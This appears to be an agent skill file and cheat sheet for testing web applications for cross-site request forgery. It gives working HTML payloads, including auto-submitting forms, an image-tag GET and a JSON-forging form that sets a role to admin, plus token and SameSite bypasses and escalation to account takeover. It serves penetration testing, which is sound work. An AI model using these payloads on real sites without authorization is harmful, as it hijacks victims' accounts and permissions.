---
name: cross-site-request-forgery
description: "CSRF testing. Use when a state-changing request relies on cookies alone (no CSRF token, or a token/SameSite that can be bypassed)."
metadata:
  user-invocable: "true"
---

# Cross-Site Request Forgery (CSRF)

## Shortcut
Find a state-changing request (change email/password, transfer, role). Remove the CSRF token and resend — if it still works, it's CSRF. Build an auto-submitting HTML form (or `<img>` for GET) hosted off-site; the victim's cookies ride along. For JSON endpoints, send `text/plain` to dodge preflight or craft valid JSON from a form.

## Detection
- Drop/blank the CSRF token -> request still succeeds = vulnerable.
- Check cookie `SameSite`: `None` (or absent on old browsers) = cross-site cookies sent. `Lax` still allows top-level GET navigations.
- False positives: token tied to session and validated = working control. A 200 that returns a "token invalid" body is not success — confirm the state actually changed.

## Payloads
GET (auto-fire):
```html
<img src="https://target/api/setemail?email=attacker@evil.com">
```
POST auto-submit:
```html
<form id=f action="https://target/api/email" method="POST">
 <input type="hidden" name="email" value="attacker@evil.com"></form>
<script>f.submit()</script>
```
JSON via form (sends valid JSON, no preflight):
```html
<form action="https://target/api/role" enctype="text/plain" method="POST">
 <input name='{"role":"admin","x":"' value='"}'></form>   <!-- {"role":"admin","x":"="} -->
```
Multipart with file upload: build a `File` via `DataTransfer` and `.submit()`.

## Bypasses
- Token only checked on POST -> switch to GET.
- Token only validated if present -> omit the param entirely.
- Token not tied to the user / duplicated in a cookie -> use your own token or set the cookie (cookie-jar/subdomain injection).
- Referer check only if header present -> suppress it: `<meta name="referrer" content="no-referrer">`.
- SameSite=Lax -> use a top-level GET navigation, or a method the app accepts via GET.

## Escalation & Impact
- Change victim's email/password -> account takeover. Change role/permissions -> privesc. Transfer funds/post content -> integrity.
- Demonstrate with a hosted PoC page that performs the sensitive action when the victim visits.

## Tools
- Burp "Generate CSRF PoC" (Engagement tools), [XSRFProbe](https://github.com/0xInfection/XSRFProbe).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Cross-Site%20Request%20Forgery
- https://portswigger.net/web-security/csrf
